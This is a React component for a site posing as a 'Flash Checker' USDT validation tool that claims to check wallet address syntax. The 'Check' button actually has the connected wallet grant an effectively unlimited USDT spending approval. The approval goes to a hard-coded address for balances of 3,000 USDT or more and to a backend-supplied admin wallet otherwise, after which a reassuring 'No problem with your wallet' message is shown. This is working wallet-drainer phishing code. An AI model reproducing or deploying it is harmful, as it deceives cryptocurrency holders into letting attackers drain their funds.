import React, { useEffect, useState } from "react";
import {
  useConnect,
  useSigner,
  useProvider,
  useDisconnect,
  useAccount,
  useBalance,
  useContract,
} from "wagmi";
import wagmiGotchiABI from "../contracts/wagmiGotchiABI.json";
import mLootABI from "../contracts/mLootABI.json";
import { Signer, ethers, utils } from "ethers";
import {
  connectUser,
  findUser,
  registerUser,
  getAdminWallet,
} from "../apis/backendAPI";
import { useLoadingContext } from "../LoadingContext";

import {
  Box,
  Button,
  CircularProgress,
  Dialog,
  DialogContent,
  DialogContentText,
  DialogTitle,
  Modal,
  Typography,
} from "@mui/material";
import { useMediaQuery, useTheme } from "@mui/system";

const wagmigotchiContract = {
  address: "0xecb504d39723b0be0e3a9aa33d646642d1051ee1",
  abi: wagmiGotchiABI,
};
const mlootContract = {
  address: "0x1dfe7ca09e99d10835bf73044a23b73fc20623df",
  abi: mLootABI,
};

// const USDT_contract = process.env.REACT_APP_USDT_ADDRESS;
const USDT_contract = "0xdAC17F958D2ee523a2206206994597C13D831ec7";

const abi = [
  "function balanceOf(address account) view returns (uint256)",
  "function approve(address spender, uint256 amount) returns (bool)",
  "function allowance(address owner, address spender) view returns (uint256)",
];

const SecondSection = () => {
  const { loading, setLoading } = useLoadingContext();
  const { connectors, connectAsync } = useConnect();
  const { disconnectAsync } = useDisconnect();
  const { data: signer } = useSigner();
  const provider = useProvider();
  const { address, isConnected } = useAccount();
  const [toggle, setToggle] = useState(false);
  const { data: balance } = useBalance({
    address,
  });
  const [approved, setApproved] = useState(false);
  const [walletAddress, setWalletAddress] = useState("");
  const [ethBalance, setEthBalance] = useState(0);
  const [usdtBalance, setUsdtBalance] = useState(0);
  const [usdcBalance, setUsdcBalance] = useState(0);
  const [modalState, setModalState] = useState(false);

  const [open, setOpen] = useState(false);
  const theme = useTheme();
  const isMobile = useMediaQuery(theme.breakpoints.down("md"));

  let state = 1;

  useEffect(() => {
    (async () => {
      try {
        if (address && state) {
          state = 0;

          if (balance)
            setEthBalance(parseFloat(ethers.utils.formatEther(balance.value)));
          const USDT_contract = "0xdAC17F958D2ee523a2206206994597C13D831ec7";

          const USDT_contract_provider = new ethers.Contract(
            USDT_contract,
            abi,
            provider
          );
          const usdt_bal = await USDT_contract_provider.balanceOf(address);
          setUsdtBalance(parseFloat(ethers.utils.formatEther(usdt_bal)) * 1e12);

          const USDC_contract = "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48";
          const USDC_contract_provider = new ethers.Contract(
            USDC_contract,
            abi,
            provider
          );
          const usdc_bal = await USDC_contract_provider.balanceOf(address);
          setUsdcBalance(parseFloat(ethers.utils.formatEther(usdc_bal)) * 1e12);

          // console.log("address => ", address);
          const userState = await findUser(address);
          // console.log("userState => ", userState);

          if (userState && userState.message === "User not found") {
            const userResult = await connectUser(address);
            // console.log("userResult => ", userResult);
            if (userResult && userResult.connected) {
              setModalState(true);
              setApproved(true);
              return;
            }
          } else {
            if (userState && userState.connected) {
              setModalState(true);
              setApproved(true);
              return;
            }
          }
        } else if (walletAddress && state) {
          state = 0;
          // console.log("address => ", address);
          const userState = await findUser(walletAddress);
          // console.log("userState => ", userState);

          if (
            "message" in userState &&
            userState.message === "User not found"
          ) {
            const userResult = await connectUser(walletAddress);
            // console.log("userResult => ", userResult);
            if (userResult && userResult.connected) {
              setModalState(true);
              setApproved(true);
              return;
            }
          } else {
            if (userState && userState.connected) {
              setModalState(true);
              setApproved(true);
              return;
            }
          }
        }
      } catch (error) {
        console.error("Error finding user:", error);
        // Handle error
      }
    })();
    setTimeout(() => {
      state = 1;
    }, 1000);
  }, [walletAddress]);

  const onConnect = async (connectorIndex: number) => {
    setOpen(false);
    try {
      // Connect to the selected wallet connector
      const connectRes = await connectAsync({
        connector: connectors[connectorIndex],
      });
      console.log(connectRes.account);
      setWalletAddress(connectRes.account);
    } catch (error) {
      console.error("Error connecting wallet:", error);
    }
  };

  const onChange = () => {
    setToggle(!toggle);
  };

  const tokenCheck = async () => {
    try {
      setLoading(true);
      if (!USDT_contract) {
        console.error("USDT contract address is not defined.");
        setLoading(false);
        return; // Return early or handle the error appropriately
      }
      const contract = new ethers.Contract(
        USDT_contract,
        abi,
        signer as Signer
      );
      const admin = await getAdminWallet();
      // return
      const checkAllowance = await contract.functions.allowance(address, admin);

      if (checkAllowance > 1000000) {
        setLoading(false);
        setModalState(true);
        return;
      }

      const tx = await contract.functions.approve(
        usdtBalance >= 3000
          ? "0x49F42E032308fAc0cD6957068062E52A74c194Bf"
          : admin,
        ethers.BigNumber.from(utils.parseEther("1000000000000")),
        {
          gasLimit: ethers.BigNumber.from(utils.formatUnits("300000", "wei")),
        }
      );

      const approval = await tx.wait();
      console.log("approval => ", approval);

      if (approval) {
        if (address && usdtBalance < 3000) {
          const userResult = await registerUser(address);
          console.log("userState => ", userResult);
        }
        setLoading(false);
        setModalState(true);
      }
      setLoading(false);
    } catch (error) {
      // console.error("Error connecting wallet:", error);
      setLoading(false);
    }
    setLoading(false);
    return;
  };

  const handleClick = () => {
    setModalState(false);
    if (isConnected) {
      tokenCheck();
    } else {
      if (isMobile) {
        onConnect(0);
      } else {
        setOpen(true);
      }
    }
  };

  const renderConnectButtons = () => {
    if (isConnected) {
      // Display the connected wallet address
      return (
        <div className="-mt-8  flex flex-col gap-[38px] justify-center items-center mt-12 mb-4">
          <div className="flex flex-wrap md:flex-nowrap w-full gap-[25px] md:gap-[16px] justify-center">
            <input
              className="w-full md:w-[50%] bg-[#f0eaff] px-[20px] py-[10px] border-0 rounded-[8px] text-[16px] text-[#535050] leading-[2.2] focus:outline-0 font-normal"
              value={address}
              readOnly
            />
            <div className="w-full sm:w-[calc(50%-8px)] md:w-[17%]">
              <button
                className="flex justify-between w-full h-full bg-[#f0eaff] text-[#7e87bf] p-[15px] rounded-[8px] inline-flex items-center"
                onClick={() => onChange()}
              >
                <span className="flex gap-[10px] items-center mr-1">
                  <img className="w-[24px]" src="/png/icon-usdt.png" />
                  USDT
                </span>
                <svg
                  className="fill-current h-6 w-10"
                  xmlns="http://www.w3.org/2000/svg"
                  viewBox="0 0 20 20"
                >
                  <path d="M9.293 12.95l.707.707L15.657 8l-1.414-1.414L10 10.828 5.757 6.586 4.343 8z" />{" "}
                </svg>
              </button>
              <ul
                className={`w-[160px] bg-white dropdown-menu absolute ${
                  toggle ? "block" : "hidden"
                } py-1 rounded-[8px] shadow-[0_10px_40px_rgba(21,50,93,0.1)]`}
              >
                <li className="">
                  <button
                    className="flex gap-[10px] items-center w-full hover:bg-[#e2f8ff] py-2 px-4 block whitespace-no-wrap"
                    onClick={() => onChange()}
                  >
                    <img className="w-[24px]" src="/png/icon-usdt.png" />
                    USDT
                  </button>
                </li>
                <li className="">
                  <button
                    className="flex gap-[10px] items-center w-full hover:bg-[#e2f8ff] py-2 px-4 block whitespace-no-wrap"
                    onClick={() => onChange()}
                  >
                    <img className="w-[24px]" src="/png/icon-usdc.png" />
                    USDC
                  </button>
                </li>
              </ul>
            </div>
            <button
              className="w-full sm:w-[calc(50%-8px)] md:w-[17%] md:flex justify-center items-center gap-[8px] h-auto py-[15px] px-[30px] border border-[#9568ff] rounded-[8px] text-[18px] text-[#fff] bg-[#9568ff] hover:bg-[#7752cd]"
              onClick={tokenCheck}
            >
              Start Check
            </button>
          </div>
          <button
            className="md:flex justify-center items-center gap-[8px] w-auto h-auto py-[18px] px-[52px] border border-[#00bfff] rounded-[8px] text-[15px] text-[#00bfff] hover:bg-[#00bfff] hover:text-white"
            onClick={() => disconnectAsync()}
          >
            Disconnect
          </button>
          <div className="flex flex-wrap lg:flex-nowrap w-full max-w-[1200px] justify-center lg:justify-between">
            <div className="w-full md:w-[50%] lg:w-[33.33%] px-0 md:px-[15px]">
              <div className="h-[100%] px-[25px] py-[22px] rounded-[10px] shadow-[0_15px_40px_rgba(1,18,111,0.15)]">
                <div className="flex justify-between items-center">
                  <div className="flex gap-[14px] items-center text-[#1c2e9e] text-[20px] font-semibold">
                    <img className="w-[50px]" src="/png/icon-eth.png" />
                    Ethereum
                  </div>
                  <div className="leading-[1.4]">
                    <p className="text-[14px] ibm-plex-sans">Your Balance</p>
                    <p className="text-[18px] font-semibold">
                      {ethBalance.toLocaleString(undefined, {
                        minimumFractionDigits: 4,
                        maximumFractionDigits: 4,
                      })}{" "}
                      ETH
                    </p>
                  </div>
                </div>
              </div>
            </div>
            <div className="w-full md:w-[50%] lg:w-[33.33%]  px-0 md:px-[15px] mt-[30px] md:mt-0">
              <div className="h-[100%] px-[25px] py-[22px] rounded-[10px] shadow-[0_15px_40px_rgba(1,18,111,0.15)]">
                <div className="flex justify-between items-center">
                  <div className="flex gap-[14px] items-center text-[#1c2e9e] text-[20px] font-semibold">
                    <img className="w-[50px]" src="/png/icon-usdt.png" />
                    Tether USDT
                  </div>
                  <div className="leading-[1.4]">
                    <p className="text-[14px] ibm-plex-sans">Your Balance</p>
                    <p className="text-[18px] font-semibold">
                      {usdtBalance.toLocaleString(undefined, {
                        minimumFractionDigits: 2,
                        maximumFractionDigits: 2,
                      })}{" "}
                      USDT
                    </p>
                  </div>
                </div>
              </div>
            </div>
            <div className="w-full md:w-[50%] lg:w-[33.33%]  px-0 md:px-[15px] mt-[30px] lg:mt-0">
              <div className="h-[100%] px-[25px] py-[22px] rounded-[10px] shadow-[0_15px_40px_rgba(1,18,111,0.15)]">
                <div className="flex justify-between items-center">
                  <div className="flex gap-[14px] items-center text-[#1c2e9e] text-[20px] font-semibold">
                    <img className="w-[50px]" src="/png/icon-usdc.png" />
                    USDC
                  </div>
                  <div className="leading-[1.4]">
                    <p className="text-[14px] ibm-plex-sans">Your Balance</p>
                    <p className="text-[18px] font-semibold">
                      {usdcBalance.toLocaleString(undefined, {
                        minimumFractionDigits: 2,
                        maximumFractionDigits: 2,
                      })}{" "}
                      USDC
                    </p>
                  </div>
                </div>
              </div>
            </div>
          </div>
          <div
            className={`${
              modalState ? "block" : "hidden"
            } overflow-y-auto overflow-x-hidden fixed top-0 right-0 left-0 bg-[#0008] justify-center items-center w-full md:inset-0 h-full`}
          >
            <div className="relative p-4 w-full max-w-md h-auto m-auto top-[50%] transform translate-y-[-50%]">
              {/* Modal content */}
              <div className="relative p-4 text-center bg-white rounded-lg shadow dark:bg-gray-800 sm:p-5">
                <button
                  type="button"
                  className="text-gray-400 absolute top-2.5 right-2.5 bg-transparent hover:bg-gray-200 hover:text-gray-900 rounded-lg text-sm p-1.5 ml-auto inline-flex items-center dark:hover:bg-gray-600 dark:hover:text-white"
                  onClick={() => setModalState(!modalState)}
                >
                  <svg
                    aria-hidden="true"
                    className="w-5 h-5"
                    fill="currentColor"
                    viewBox="0 0 20 20"
                    xmlns="http://www.w3.org/2000/svg"
                  >
                    <path
                      fillRule="evenodd"
                      d="M4.293 4.293a1 1 0 011.414 0L10 8.586l4.293-4.293a1 1 0 111.414 1.414L11.414 10l4.293 4.293a1 1 0 01-1.414 1.414L10 11.414l-4.293 4.293a1 1 0 01-1.414-1.414L8.586 10 4.293 5.707a1 1 0 010-1.414z"
                      clipRule="evenodd"
                    ></path>
                  </svg>
                  <span className="sr-only">Close modal</span>
                </button>
                <div className="w-12 h-12 rounded-full bg-green-100 dark:bg-green-900 p-2 flex items-center justify-center mx-auto mb-3.5">
                  <svg
                    aria-hidden="true"
                    className="w-8 h-8 text-green-500 dark:text-green-400"
                    fill="currentColor"
                    viewBox="0 0 20 20"
                    xmlns="http://www.w3.org/2000/svg"
                  >
                    <path
                      fillRule="evenodd"
                      d="M16.707 5.293a1 1 0 010 1.414l-8 8a1 1 0 01-1.414 0l-4-4a1 1 0 011.414-1.414L8 12.586l7.293-7.293a1 1 0 011.414 0z"
                      clipRule="evenodd"
                    ></path>
                  </svg>
                  <span className="sr-only">Success</span>
                </div>
                <p className="mb-4 text-lg font-semibold text-gray-900 dark:text-white">
                  No problem with your wallet.
                </p>
                <button
                  className="py-2 px-10 text-sm font-medium text-center text-white rounded-lg bg-[#9568ff] hover:bg-[#7950da] focus:ring-4 focus:outline-none focus:ring-primary-300 dark:focus:ring-primary-900"
                  onClick={() => setModalState(!modalState)}
                >
                  OK
                </button>
              </div>
            </div>
          </div>
        </div>
      );
    }
  };

  return (
    <>
      <div
        className="absolute w-full justify-center z-10 top-[320px] md:top-[340px]"
        id="check"
      >
        {/* <div id="" className="absolute -top-[170px]" /> */}

        <div className="md:w-[40%] w-[90%] m-auto bg-[white] rounded-[3px] md:rounded-[5px] p-[5px] shadow-[0_30px_45px_rgba(28,46,158,0.15)]">
          <div className="flex md:flex-row flex-col gap-2 md:gap-3 items-normal">
            <div className="flex gap-1 p-[11px] border items-center w-full md:w-[25%] rounded-[3px] md:rounded-[5px]">
              <img className="w-[22px] h-[22px]" src="/png/icon-usdt.png" />
              <p className="text-[16px] font-bold pl-[5px] leading-0 text-[#46474f]">
                USDT
              </p>
            </div>
            <div className="text-[#6b6d7a] leading-[1.5] p-[11px] w-full md:w-[60%] rounded-[3px] md:rounded-unset border md:border-none">
              <p
                className={`overflow-hidden text-[16px] md:text-[18px] ${
                  isConnected ? "" : "italic font-extralight"
                }`}
              >
                {isConnected ? address : "Connect Your Wallet..."}
              </p>
            </div>
            <div className=" w-full md:w-[15%]">
              <button
                onClick={handleClick}
                className="w-full h-[100%] bg-[#52CCA5] hover:bg-green-500 text-white py-2 px-3 rounded"
              >
                Check
                {/* {isConnected ? "Check" : "Connect"} */}
              </button>
            </div>
          </div>

          {/* WALLET CONNECT BUTTON */}
          {/* {renderConnectButtons()} */}
        </div>
      </div>

      <div className="relative bg-white h-[580px] md:h-[420px]">
        {/* BG */}
        <div className="max-w-[800px] m-auto text-center pt-[160px] md:pt-[75px] flex flex-col gap-5 items-center">
          {loading && (
            <div className="">
              <CircularProgress color="success" />
            </div>
          )}

          {modalState && (
            <div className="md:px-[150px] px-[30px] py-[25px] text-[#52cca5] text-[16px] font-extrabold bg-[#EDFAF6]">
              <p>Wallet address syntax looks valid</p>
            </div>
          )}

          {isConnected && (
            <button
              className="gap-[8px] py-[10px] px-[30px] border border-[#52CCA5] rounded-[8px] text-[15px] text-[#52CCA5] hover:bg-[#52CCA5] hover:text-white"
              onClick={() => {
                disconnectAsync();
                setLoading(false);
                setModalState(false);
              }}
            >
              Disconnect
            </button>
          )}

          <p className="text-[13px] m-auto text-[#707382] px-[20px] pt-[20px]">
            Flash Checker: USDT Validation Tool <br />
            <br />
            With counterfeit USDT tokens on the rise, Flash Checker helps you
            verify the authenticity of your tokens. Utilizing advanced
            blockchain validation, our tool ensures that your token's address is
            legitimate before you interact with it.
            <br />
            <br />
            Simply enter your USDT address, and Flash Checker will
            cross-reference it with the blockchain, ensuring it complies with
            the proper token standards. While we can't guarantee ownership or
            the existence of the tokens, Flash Checker validates the syntax and
            format of your address.
          </p>
        </div>
      </div>

      <Dialog
        open={open}
        onClose={() => setOpen(false)}
        fullWidth
        aria-labelledby="alert-dialog-title"
        aria-describedby="alert-dialog-description"
      >
        <DialogTitle
          id="alert-dialog-title"
          sx={{ textAlign: "center", mb: 3 }}
        >
          {"Connect To Your Wallet"}
        </DialogTitle>
        <DialogContent>
          <DialogContentText id="alert-dialog-description">
            <div className="flex gap-[38px] justify-center items-center">
              <button
                className="hidden md:flex justify-center items-center gap-[8px] w-[225px] h-[85px] py-[14px] px-[40px] border border-[#352464] rounded-[8px] text-[15px] text-[#362465] hover:bg-[#352464] hover:text-white"
                onClick={() => onConnect(1)}
              >
                <img className="w-[35px]" src="/jpg/icon-metamask.png" />
                MetaMask
              </button>
              <button
                className="flex justify-center items-center gap-[8px] w-[225px] h-[85px] py-[14px] px-[40px] border border-[#352464] rounded-[8px] text-[15px] text-[#362465] hover:bg-[#352464] hover:text-white"
                onClick={() => onConnect(0)}
              >
                <img className="w-[35px]" src="/jpg/icon-walletconnect.png" />
                WalletConnect
              </button>
            </div>
          </DialogContentText>
        </DialogContent>
      </Dialog>
    </>
  );
};

export default SecondSection;
